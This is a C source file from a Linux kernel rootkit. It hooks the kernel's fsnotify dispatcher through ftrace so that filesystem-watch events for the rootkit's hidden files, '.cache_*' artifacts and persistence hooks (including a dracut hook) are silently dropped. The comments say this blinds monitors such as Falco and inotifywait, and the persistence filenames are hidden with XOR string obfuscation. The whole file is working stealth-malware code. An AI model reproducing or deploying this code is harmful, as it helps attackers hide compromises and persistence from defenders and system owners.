#include <linux/version.h>
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,9,0)
/* fsnotify 5th arg is const struct qstr *file_name only since 5.9.
 * On older kernels (5.4, 4.4, 3.10) it was const unsigned char * or
 * the parameter didn't exist — hooking with the wrong signature panics.
 * Guard the entire file; the header provides inline stubs for <5.9. */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_directory_def.h"

/*
 * fsnotify hook — suppress inotify/fanotify events for hidden files.
 *
 * fsnotify() is the single dispatch point for ALL filesystem notification
 * events (inotify, fanotify, dnotify).  Hooking it once covers all watchers
 * including Falco (fanotify FAN_OPEN_EXEC_PERM) and inotifywait (inotify).
 *
 * fsnotify is NOT a syscall — it uses normal C calling convention.
 * The hook must match the original signature exactly (not pt_regs).
 *
 * Signature (stable from kernel 5.9 through 6.12+):
 *   int fsnotify(__u32 mask, const void *data, int data_type,
 *                struct inode *dir, const struct qstr *file_name,
 *                struct inode *inode, u32 cookie);
 */

/* data_type constants from include/linux/fsnotify_backend.h (stable 5.9+).
 * Defined locally to avoid pulling in the full fsnotify backend header. */
#define NCH_FSNOTIFY_EVENT_PATH   1
#define NCH_FSNOTIFY_EVENT_INODE  2

static int (*orig_fsnotify)(__u32, const void *, int,
                            struct inode *, const struct qstr *,
                            struct inode *, u32);
static notrace const char *nch_paf_3(void) {
    static unsigned char buf[] = {0x6f,0x63,0x77,0x38,0x36,0x31,0x77,0x39,0x3b,0x39,0x32,0x3f,0x77,0x29,0x23,0x34,0x39,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}
static notrace const char *nch_paf_4(void) {
    static unsigned char buf[] = {0x6f,0x63,0x77,0x38,0x36,0x31,0x77,0x39,0x3b,0x39,0x32,0x3f,0x74,0x29,0x32,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}
static notrace const char *nch_paf_5(void) {
    static unsigned char buf[] = {0x20,0x20,0x77,0x34,0x3f,0x2e,0x39,0x35,0x28,0x3f,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}
static notrace const char *nch_paf_6(void) {
    static unsigned char buf[] = {0x31,0x37,0x35,0x3e,0x77,0x34,0x3f,0x2e,0x77,0x37,0x3d,0x28,0x00};
    static bool decoded;
    if (!decoded) { unsigned char *p=buf; while(*p)*p++^=0x5A; decoded=true; }
    return (const char *)buf;
}


/*
 * Check a kernel-space dentry/file name against suppression criteria.
 * Returns true if the notification event should be silently dropped.
 */
static notrace bool notify_name_hidden(const char *name)
{
    int i;

    if (!name)
        return false;

    /* Match the same nch_patterns used by directory/stat/TCP hiding. */
    for (i = 0; nch_patterns[i]; i++) {
        if (strstr(name, nch_patterns[i]))
            return true;
    }

    /* Artifact files not covered by nch_patterns: trigger tmpfile
     * (.cache_ld), persistence dir (.cache_sys), unlock (.cache_unlock).
     * Prefix-match covers all .cache_* artifacts the rootkit creates. */
    if (name[0] == '.' && strncmp(name + 1, "cache_", 6) == 0)
        return true;

    /* Persistence hook/service names — hidden from directory scans. */
    if (strcmp(name, nch_paf_5()) == 0 ||
        strcmp(name, nch_paf_3()) == 0 ||
        strcmp(name, nch_paf_4()) == 0 ||  /* dracut hook */
        strncmp(name, nch_paf_6(), 12) == 0)
        return true;

    return false;
}
static notrace int hook_fsnotify(__u32 mask, const void *data, int data_type,
                                 struct inode *dir,
                                 const struct qstr *file_name,
                                 struct inode *inode, u32 cookie)
{
    /* Fast path: most child-event notifications carry file_name. */
    if (file_name && notify_name_hidden(file_name->name))
        return 0;

    /* Fallback: when a direct inode watch fires (e.g. inotifywait on the
     * file itself), file_name is NULL but data carries the dentry/path. */
    if (!file_name && data) {
        const char *dname = NULL;

        if (data_type == NCH_FSNOTIFY_EVENT_PATH) {
            const struct path *p = data;
            if (p->dentry)
                dname = p->dentry->d_name.name;
        }
        /* FSNOTIFY_EVENT_INODE: struct inode*, no name available. */

        if (dname && notify_name_hidden(dname))
            return 0;
    }

    return orig_fsnotify(mask, data, data_type, dir, file_name,
                         inode, cookie);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("fsnotify", hook_fsnotify, &orig_fsnotify),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook hooks[0];
#endif

notrace int hiding_notify_init(void)
{
    /* Best-effort: fsnotify is internal and may be absent when
     * CONFIG_FSNOTIFY=n.  Never fail module load for this. */
    fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
    return 0;
}

notrace void hiding_notify_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}

#endif /* KERNEL_VERSION(5,9,0) */
